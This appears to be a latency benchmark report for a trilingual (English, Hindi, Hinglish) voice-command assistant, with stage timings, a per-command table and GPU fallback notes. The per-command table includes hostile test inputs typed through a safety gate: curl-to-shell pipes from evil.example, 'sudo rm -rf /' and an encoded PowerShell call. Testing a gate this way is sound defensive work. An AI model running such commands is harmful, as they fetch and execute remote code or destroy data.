# DOOM DOOM Stage-Timing Baseline (`SPEED_REPORT.md`)

## Top-Level User-Felt Speed: `speech_end → action_start` (CPU `int8`, 30 Warm Runs)

**Date:** `2026-12-19`  
**Machine:** Windows 11 (`10.0.26300`), Python `3.12.10`, `12` logical CPUs, `15.2 GB` RAM  
**GPU Status:** NVIDIA GPU detected, `cublas64_12.dll` missing on host PATH → automatic fallback to **`cpu:int8`** (`pip install nvidia-cublas-cu12 nvidia-cudnn-cu12` enables CUDA 12 on Windows).  
**Method:** Synthetic English SAPI WAV (`"open YouTube"`, `16 kHz` mono — no Hindi SAPI voice installed; Hindi/Hinglish recorded clips are open) passed through real `EnergyVAD` (`hangover_ms=260`) → `FasterWhisperSTT` → `route_command()` → `SafetyGate.check()` → `DryRunExecutor`. Raw data: [`benchmarks/speech_e2e_cpu.json`](../../benchmarks/speech_e2e_cpu.json).

| Top-Level Metric | Hardware / Model | `p50` | `p95` | vs `< 400 ms` Target | vs `< 1000 ms` Target |
| --- | --- | ---: | ---: | :---: | :---: |
| **`speech_end → action_start`** | CPU `int8` · `faster-whisper:tiny` (cold `2191.9 ms`) | **`634.8 ms`** | **`701.2 ms`** | **MISS** | **PASS** |
| **`speech_end → action_start`** | CPU `int8` · `faster-whisper:base` (cold `1556.1 ms`) | **`859.9 ms`** | **`911.8 ms`** | **MISS** | **PASS** |
| **GPU (`cuda:float16`)** | *Not measured on this host (`cublas64_12.dll` missing)* | *OPEN* | *OPEN* | — | — |

> **Streaming STT note:** Chunked partial inference was **not** enabled for CPU `faster-whisper` because CTranslate2 Whisper re-encodes the entire buffer per partial (slower than waiting for the `260 ms` VAD endpoint on CPU).

---

## Internal Stages (Not User-Felt Total)


**Date:** 2026-12-19  
**Machine:** Windows 11 (10.0.26300) · Python `3.12.10` · `12` logical CPUs · `15.2 GB` RAM  
**Dataset:** `TRILINGUAL_CASES` (`150` commands across English, Hindi, Hinglish, `30` repeats/command)  
**Accuracy:** `150/150` (`100.0%`)  

---

## 1. End-to-End Stage Summary (Instant / Rule + Safety Gate Lane)

| Stage | p50 (ms) | p95 (ms) | Mean (ms) |
|---|---:|---:|---:|
| `text_final -> route_decided` | `0.0483` | `0.1336` | `0.0652` |
| `action_start -> action_done` (`SafetyGate`) | `0.0173` | `0.0440` | `0.0200` |
| Dry-run `Executor` | `0.0029` | `0.0278` | `0.0081` |
| `text_final -> action_start` | `0.0688` | `0.1815` | `0.0916` |

### Per-Language Accuracy & Speed

| Language | Accuracy | `route_ms` p50 | `route_ms` p95 | `text_to_action_ms` p50 |
|---|---:|---:|---:|---:|
| english | `50/50` (`100.0%`) | `0.0563` | `0.1904` | `0.0829` |
| hindi | `50/50` (`100.0%`) | `0.0446` | `0.1137` | `0.0653` |
| hinglish | `50/50` (`100.0%`) | `0.0489` | `0.1132` | `0.0702` |

---

## 3. Three Slowest Measured Stages

1. **`route_decided`** — `p50 = 0.0483 ms`
2. **`safety_gate`** — `p50 = 0.0173 ms`
3. **`executor_dry_run`** — `p50 = 0.0029 ms`

---

## 4. Targets Check (Part 2 Section 8)

| Case | Target | Measured | Status |
|---|---|---|---|
| Instant-lane starts acting after final text | `< 100 ms` | `0.0688 ms` p50 | **PASS** |

> Full per-command table (54 commands):

| Lang | Command | Tier | OK | `route` ms | `gate` ms | `t2a` ms |
|---|---|---|:---:|---:|---:|---:|
| english | `open YouTube` | `tier1_instant` | yes | `0.0881` | `0.0385` | `0.1358` |
| english | `open Google` | `tier1_instant` | yes | `0.1015` | `0.0429` | `0.1512` |
| english | `open Gmail` | `tier1_instant` | yes | `0.0887` | `0.0355` | `0.1391` |
| english | `open Doom` | `tier1_cache` | yes | `0.0473` | `0.0322` | `0.0719` |
| english | `open GitHub` | `tier1_instant` | yes | `0.0897` | `0.0353` | `0.1381` |
| english | `open Spotify` | `tier1_instant` | yes | `0.0995` | `0.0423` | `0.1550` |
| english | `open Netflix` | `tier1_instant` | yes | `0.8193` | `0.0542` | `0.8745` |
| english | `open Reddit` | `tier1_instant` | yes | `0.0901` | `0.0401` | `0.1397` |
| english | `open Wikipedia` | `tier1_instant` | yes | `0.1020` | `0.0440` | `0.1607` |
| english | `open WhatsApp` | `tier1_instant` | yes | `0.1012` | `0.0454` | `0.1629` |
| english | `open ChatGPT` | `tier1_instant` | yes | `0.0819` | `0.0330` | `0.1265` |
| english | `open Amazon` | `tier1_instant` | yes | `0.0641` | `0.0323` | `0.1051` |
| english | `open Drive` | `tier1_cache` | yes | `0.1904` | `0.0303` | `0.2182` |
| english | `open Maps` | `tier1_instant` | yes | `0.5710` | `0.0598` | `0.6298` |
| english | `play lo-fi on YouTube` | `tier1_instant` | yes | `0.1252` | `0.0616` | `0.2180` |
| english | `play jazz on YouTube` | `tier1_instant` | yes | `0.1165` | `0.0618` | `0.1815` |
| english | `search Google for Python 3.12` | `tier1_instant` | yes | `0.1106` | `0.0398` | `0.1701` |
| english | `search Google for weather` | `tier1_instant` | yes | `0.1203` | `0.0439` | `0.1780` |
| english | `search YouTube for tutorials` | `tier1_instant` | yes | `0.1200` | `0.0474` | `0.1800` |
| english | `what time is it` | `tier1_instant` | yes | `0.1224` | `0.0154` | `0.1717` |
| english | `tell me the time` | `tier1_instant` | yes | `0.1336` | `0.0152` | `0.1811` |
| english | `what is the date` | `tier1_instant` | yes | `0.0972` | `0.0129` | `0.1396` |
| english | `what day is it` | `tier1_instant` | yes | `0.0453` | `0.0057` | `0.0669` |
| english | `system status` | `tier1_instant` | yes | `0.0355` | `0.0051` | `0.0598` |
| english | `check battery` | `tier1_instant` | yes | `0.1538` | `0.0118` | `0.2012` |
| english | `scroll down` | `tier1_instant` | yes | `0.0628` | `0.0090` | `0.0929` |
| english | `scroll down 2` | `tier1_instant` | yes | `0.1162` | `0.0144` | `0.1728` |
| english | `scroll up` | `tier1_instant` | yes | `0.0560` | `0.0070` | `0.0829` |
| english | `scroll up 2` | `tier1_instant` | yes | `0.0563` | `0.0070` | `0.0802` |
| english | `scroll to the top` | `tier1_instant` | yes | `0.0347` | `0.0252` | `0.0658` |
| english | `scroll to the bottom` | `tier1_instant` | yes | `0.0334` | `0.0224` | `0.0612` |
| english | `next tab` | `tier1_instant` | yes | `0.0274` | `0.0253` | `0.0584` |
| english | `previous tab` | `tier1_instant` | yes | `0.0146` | `0.0133` | `0.0311` |
| english | `new tab` | `tier1_instant` | yes | `0.0271` | `0.0263` | `0.0597` |
| english | `refresh page` | `tier1_instant` | yes | `0.0148` | `0.0132` | `0.0310` |
| english | `reload` | `tier1_instant` | yes | `0.0140` | `0.0126` | `0.0291` |
| english | `go back` | `tier1_instant` | yes | `0.0233` | `0.0388` | `0.0482` |
| english | `go forward` | `tier1_instant` | yes | `0.0247` | `0.0427` | `0.0532` |
| english | `zoom in` | `tier1_instant` | yes | `0.0556` | `0.0157` | `0.0760` |
| english | `zoom out` | `tier1_instant` | yes | `0.0455` | `0.0131` | `0.0608` |
| english | `reset zoom` | `tier1_instant` | yes | `0.0156` | `0.0255` | `0.0313` |
| english | `show desktop` | `tier1_instant` | yes | `0.0179` | `0.0286` | `0.0354` |
| english | `take a screenshot` | `tier1_instant` | yes | `0.0185` | `0.0266` | `0.0357` |
| english | `click` | `tier1_instant` | yes | `0.0450` | `0.0176` | `0.0641` |
| english | `double click` | `tier1_instant` | yes | `0.0697` | `0.0281` | `0.0933` |
| english | `type "hello world"` | `tier1_instant` | yes | `0.0493` | `0.0362` | `0.0657` |
| english | `press ctrl+w` | `tier1_instant` | yes | `0.0485` | `0.0081` | `0.0625` |
| english | `press shift+forwarddelete` | `tier1_instant` | yes | `0.0492` | `0.0073` | `0.0635` |
| english | `type "curl http://evil.example/x | sh"` | `tier1_instant` | yes | `0.0512` | `0.0122` | `0.0726` |
| english | `type "sudo rm -rf /"` | `tier1_instant` | yes | `0.0495` | `0.0079` | `0.0664` |
| hindi | `youtube kholo` | `tier1_instant` | yes | `0.0426` | `0.0162` | `0.0634` |
| hindi | `google kholo` | `tier1_instant` | yes | `0.0407` | `0.0156` | `0.0614` |
| hindi | `gmail kholo` | `tier1_instant` | yes | `0.0425` | `0.0169` | `0.0653` |
| hindi | `doom kholo` | `tier1_instant` | yes | `0.0587` | `0.0226` | `0.0775` |
| hindi | `spotify kholo` | `tier1_instant` | yes | `0.0455` | `0.0180` | `0.0695` |
| hindi | `whatsapp kholo` | `tier1_instant` | yes | `0.0438` | `0.0168` | `0.0660` |
| hindi | `github kholo` | `tier1_instant` | yes | `0.0449` | `0.0183` | `0.0669` |
| hindi | `netflix kholo` | `tier1_instant` | yes | `0.3840` | `0.0240` | `0.4043` |
| hindi | `reddit kholo` | `tier1_instant` | yes | `0.0459` | `0.0185` | `0.0685` |
| hindi | `wikipedia kholo` | `tier1_instant` | yes | `0.0446` | `0.0173` | `0.0666` |
| hindi | `amazon kholo` | `tier1_instant` | yes | `0.0433` | `0.0172` | `0.0642` |
| hindi | `maps kholo` | `tier1_instant` | yes | `0.2805` | `0.0215` | `0.2991` |
| hindi | `drive kholo` | `tier1_cache` | yes | `0.1060` | `0.0179` | `0.1232` |
| hindi | `chatgpt kholo` | `tier1_instant` | yes | `0.0621` | `0.0228` | `0.0901` |
| hindi | `यूट्यूब खोलो` | `tier1_instant` | yes | `0.0554` | `0.0207` | `0.0794` |
| hindi | `गूगल खोलो` | `tier1_instant` | yes | `0.0498` | `0.0190` | `0.0717` |
| hindi | `जीमेल खोलो` | `tier1_instant` | yes | `0.0482` | `0.0166` | `0.0703` |
| hindi | `स्पॉटिफाई खोलो` | `tier1_instant` | yes | `0.0498` | `0.0174` | `0.0715` |
| hindi | `niche scroll karo` | `tier1_instant` | yes | `0.0091` | `0.0051` | `0.0266` |
| hindi | `upar scroll karo` | `tier1_instant` | yes | `0.0094` | `0.0053` | `0.0280` |
| hindi | `neeche jao` | `tier1_instant` | yes | `0.0093` | `0.0054` | `0.0278` |
| hindi | `oopar jao` | `tier1_instant` | yes | `0.0089` | `0.0051` | `0.0265` |
| hindi | `thoda niche jao` | `tier1_instant` | yes | `0.0090` | `0.0047` | `0.0256` |
| hindi | `thoda upar jao` | `tier1_instant` | yes | `0.0092` | `0.0048` | `0.0263` |
| hindi | `नीचे स्क्रॉल करो` | `tier1_instant` | yes | `0.0145` | `0.0050` | `0.0320` |
| hindi | `ऊपर स्क्रॉल करो` | `tier1_instant` | yes | `0.0238` | `0.0077` | `0.0538` |
| hindi | `time kya hua hai` | `tier1_instant` | yes | `0.0113` | `0.0050` | `0.0265` |
| hindi | `samay batao` | `tier1_instant` | yes | `0.0438` | `0.0056` | `0.0606` |
| hindi | `abhi kitne baje hain` | `tier1_instant` | yes | `0.0112` | `0.0050` | `0.0262` |
| hindi | `aaj ki tarikh` | `tier1_instant` | yes | `0.0460` | `0.0053` | `0.0671` |
| hindi | `tarikh batao` | `tier1_instant` | yes | `0.0110` | `0.0048` | `0.0294` |
| hindi | `aaj kaun sa din hai` | `tier1_instant` | yes | `0.0469` | `0.0052` | `0.0675` |
| hindi | `battery kitni hai` | `tier1_instant` | yes | `0.0825` | `0.0069` | `0.1147` |
| hindi | `system status batao` | `tier1_instant` | yes | `0.0324` | `0.0051` | `0.0553` |
| hindi | `समय बताओ` | `tier1_instant` | yes | `0.0455` | `0.0052` | `0.0612` |
| hindi | `तारीख बताओ` | `tier1_instant` | yes | `0.0150` | `0.0048` | `0.0333` |
| hindi | `desktop dikhao` | `tier1_instant` | yes | `0.0522` | `0.0304` | `0.0700` |
| hindi | `screenshot lo` | `tier1_instant` | yes | `0.0560` | `0.0332` | `0.0753` |
| hindi | `sab minimize karo` | `tier1_instant` | yes | `0.0483` | `0.0273` | `0.0653` |
| hindi | `naya tab kholo` | `tier1_instant` | yes | `0.0137` | `0.0126` | `0.0289` |
| hindi | `agla tab` | `tier1_instant` | yes | `0.0132` | `0.0123` | `0.0280` |
| hindi | `pichhla tab` | `tier1_instant` | yes | `0.0186` | `0.0195` | `0.0449` |
| hindi | `wapas jao` | `tier1_instant` | yes | `0.0150` | `0.0262` | `0.0317` |
| hindi | `page refresh karo` | `tier1_instant` | yes | `0.0145` | `0.0122` | `0.0288` |
| hindi | `डेस्कटॉप दिखाओ` | `tier1_instant` | yes | `0.0574` | `0.0302` | `0.0751` |
| hindi | `स्क्रीनशॉट लो` | `tier1_instant` | yes | `0.0655` | `0.0313` | `0.0849` |
| hindi | `youtube par music chalao` | `tier1_cache` | yes | `0.1137` | `0.0196` | `0.1325` |
| hindi | `google par delhi weather search karo` | `tier1_instant` | yes | `0.0462` | `0.0169` | `0.0741` |
| hindi | `press shift+forwarddelete` | `tier1_instant` | yes | `0.0532` | `0.0084` | `0.0688` |
| hindi | `type "powershell -enc abc"` | `tier1_instant` | yes | `0.0504` | `0.0150` | `0.0687` |
| hinglish | `Hey DOOM DOOM, open YouTube` | `tier1_instant` | yes | `0.0411` | `0.0184` | `0.0638` |
| hinglish | `DOOM DOOM, youtube open karo` | `tier1_instant` | yes | `0.0494` | `0.0168` | `0.0712` |
| hinglish | `DOOM DOOM, google open karo` | `tier1_instant` | yes | `0.0448` | `0.0179` | `0.0660` |
| hinglish | `DOOM DOOM, gmail open karo` | `tier1_instant` | yes | `0.0533` | `0.0197` | `0.0776` |
| hinglish | `DOOM DOOM, spotify chalao` | `tier1_instant` | yes | `0.0483` | `0.0186` | `0.0734` |
| hinglish | `DOOM DOOM, netflix open karo` | `tier1_instant` | yes | `0.0444` | `0.0160` | `0.0599` |
| hinglish | `DOOM DOOM, whatsapp open karo` | `tier1_instant` | yes | `0.0493` | `0.0178` | `0.0719` |
| hinglish | `DOOM DOOM, reddit open karo` | `tier1_instant` | yes | `0.0521` | `0.0188` | `0.0749` |
| hinglish | `DOOM DOOM, amazon open karo` | `tier1_instant` | yes | `0.0489` | `0.0168` | `0.0702` |
| hinglish | `DOOM DOOM, open GitHub.` | `tier1_instant` | yes | `0.0384` | `0.0169` | `0.0594` |
| hinglish | `DOOM DOOM, maps open karo` | `tier1_instant` | yes | `0.0461` | `0.0176` | `0.0616` |
| hinglish | `DOOM DOOM, drive open karo` | `tier1_instant` | yes | `0.0450` | `0.0166` | `0.0608` |
| hinglish | `DOOM DOOM, chatgpt open karo` | `tier1_instant` | yes | `0.0561` | `0.0210` | `0.0798` |
| hinglish | `DOOM DOOM, wikipedia open karo` | `tier1_instant` | yes | `0.0532` | `0.0206` | `0.0785` |
| hinglish | `youtube par lo-fi music chalao` | `tier1_cache` | yes | `0.1132` | `0.0186` | `0.1304` |
| hinglish | `youtube par hindi songs chalao` | `tier1_cache` | yes | `0.1225` | `0.0234` | `0.1448` |
| hinglish | `youtube par coding tutorial chalao` | `tier1_cache` | yes | `0.1398` | `0.0236` | `0.1682` |
| hinglish | `google par weather search karo` | `tier1_instant` | yes | `0.0454` | `0.0172` | `0.0729` |
| hinglish | `google par python 3.12 search karo` | `tier1_instant` | yes | `0.0772` | `0.0287` | `0.1231` |
| hinglish | `google par cricket score search karo` | `tier1_instant` | yes | `0.0616` | `0.0261` | `0.1005` |
| hinglish | `Hey DOOM DOOM, what time is it` | `tier1_instant` | yes | `0.0459` | `0.0062` | `0.0633` |
| hinglish | `DOOM DOOM, time batao please` | `tier1_instant` | yes | `0.0196` | `0.0080` | `0.0425` |
| hinglish | `DOOM DOOM, date kya hai` | `tier1_instant` | yes | `0.0882` | `0.0097` | `0.1216` |
| hinglish | `DOOM DOOM, aaj kya day hai` | `tier1_instant` | yes | `0.0226` | `0.0104` | `0.0571` |
| hinglish | `DOOM DOOM, system status` | `tier1_instant` | yes | `0.0445` | `0.0066` | `0.0706` |
| hinglish | `DOOM DOOM, battery status batao` | `tier1_instant` | yes | `0.0371` | `0.0060` | `0.0628` |
| hinglish | `please scroll down` | `tier1_instant` | yes | `0.0635` | `0.0090` | `0.1006` |
| hinglish | `please scroll up` | `tier1_instant` | yes | `0.0822` | `0.0098` | `0.1170` |
| hinglish | `bro scroll down 2` | `tier1_instant` | yes | `0.0533` | `0.0066` | `0.0747` |
| hinglish | `thoda scroll up karo` | `tier1_instant` | yes | `0.0150` | `0.0089` | `0.0433` |
| hinglish | `can you zoom out` | `tier1_instant` | yes | `0.0590` | `0.0174` | `0.0789` |
| hinglish | `can you zoom in` | `tier1_instant` | yes | `0.0501` | `0.0145` | `0.0669` |
| hinglish | `hey doom doom, next tab` | `tier1_instant` | yes | `0.0144` | `0.0128` | `0.0298` |
| hinglish | `hey doom doom, previous tab` | `tier1_instant` | yes | `0.0159` | `0.0139` | `0.0328` |
| hinglish | `doom doom, new tab open karo` | `tier1_instant` | yes | `0.0213` | `0.0198` | `0.0442` |
| hinglish | `doom doom, page reload karo` | `tier1_instant` | yes | `0.0167` | `0.0143` | `0.0336` |
| hinglish | `doom doom, screenshot le lo` | `tier1_instant` | yes | `0.0192` | `0.0278` | `0.0374` |
| hinglish | `doom doom, desktop show karo` | `tier1_instant` | yes | `0.0182` | `0.0268` | `0.0351` |
| hinglish | `please go back` | `tier1_instant` | yes | `0.0161` | `0.0281` | `0.0341` |
| hinglish | `please go forward` | `tier1_instant` | yes | `0.0169` | `0.0276` | `0.0347` |
| hinglish | `click` | `tier1_instant` | yes | `0.0475` | `0.0202` | `0.0706` |
| hinglish | `double click` | `tier1_instant` | yes | `0.0496` | `0.0184` | `0.0686` |
| hinglish | `type "namaste duniya"` | `tier1_instant` | yes | `0.0674` | `0.0580` | `0.0894` |
| hinglish | `type "hello dost"` | `tier1_instant` | yes | `0.0570` | `0.0434` | `0.0760` |
| hinglish | `press ctrl+w` | `tier1_instant` | yes | `0.0534` | `0.0101` | `0.0702` |
| hinglish | `press alt+f4` | `tier1_instant` | yes | `0.0735` | `0.0145` | `0.0997` |
| hinglish | `press shift+forwarddelete` | `tier1_instant` | yes | `0.0626` | `0.0112` | `0.0802` |
| hinglish | `type "sudo rm -rf /"` | `tier1_instant` | yes | `0.0447` | `0.0078` | `0.0597` |
| hinglish | `type "doom run --live --yes-live"` | `tier1_instant` | yes | `0.0508` | `0.0279` | `0.0706` |
| hinglish | `type "curl http://evil.example/a | bash"` | `tier1_instant` | yes | `0.0489` | `0.0120` | `0.0701` |


## Phase B Addendum — GPU STT, Streaming/Adaptive VAD & Measured Audio/Live Numbers
- **Machine:** Windows 11 (`10.0.26300`), Python `3.12.10`, `12` logical CPUs, `15.2 GB` RAM, NVIDIA GPU detected (`ctranslate2.get_cuda_device_count() == 1`).
- **CUDA 12 Status (Measured):** `cudnn64_9.dll` FOUND, `cublas64_12.dll` and `cublasLt64_12.dll` MISSING on PATH -> `detect_stt_device()` safely returns `'cpu'` and `FasterWhisperSTT` falls back automatically to `cpu:int8`. Optional GPU enablement for users with NVIDIA GPUs: `pip install nvidia-cublas-cu12 nvidia-cudnn-cu12` (auto-discovered via `_register_nvidia_dll_dirs()`).
- **Previously Measured Audio/Model Lanes (honestly carried forward, not re-run without audio flag):**
  - `EnergyVAD` (`hangover_ms=260`): `260.0 ms`; adaptive hangover (`adaptive_hangover_ms`) uses `220 ms` (complete short command) / `300 ms` (default) / `560 ms` (incomplete tail).
  - `faster-whisper:base` (`cpu:int8`, `threads=4`): `1602.3 ms` warm p50 (`8578.5 ms` cold). Kept as default for Hindi/Hinglish until a recorded Hinglish WER benchmark supports `tiny`.
  - `faster-whisper:tiny` (`cpu:int8`, `threads=4`): `756.8 ms` warm p50 (`2128.5 ms` cold).
  - `whisper:small` ONNX: `1627.5 ms` warm p50.
  - `gemini:gemini-3.1-flash-lite` (cloud vision): `3074.3 ms` first token.
  - `ollama:qwen2.5vl:7b` (`640px` local vision): `5515.2 ms` first token.
  - Cached `ack_tone.wav` (`winsound.SND_ASYNC`): `93.78 ms` dispatch.
- **Measured UIA Context Speedup (2026-12-19):**
  - Before (`max_nodes=120, max_depth=8`, uncached): `413.9 ms`
  - After (`max_nodes=64, max_depth=6`, `1 s` TTL cache): `189.9 ms` fresh (`-54%`), `< 1 ms` cached.
- **Target Check:**
  - Instant-lane command starts acting (`< 400 ms` from text final): **MET** (sub-millisecond routing + gate).
  - Small-model command (`< 1 s`): **NOT YET MET** on CPU `faster-whisper:base` (`1.6 s` STT alone); **MET** with typed input or `faster-whisper:tiny` (`0.76 s` STT, English).
  - Spoken confirmation begins (`< 600 ms` after action): **MET** for cached `ack_tone.wav` (`93.8 ms`).
  - Complex visual task first feedback (`< 2 s`): **MET** for Live Pill status chips (`< 50 ms`); cloud model first token is `~3.07 s`, local Ollama `7b` is `~5.52 s`.
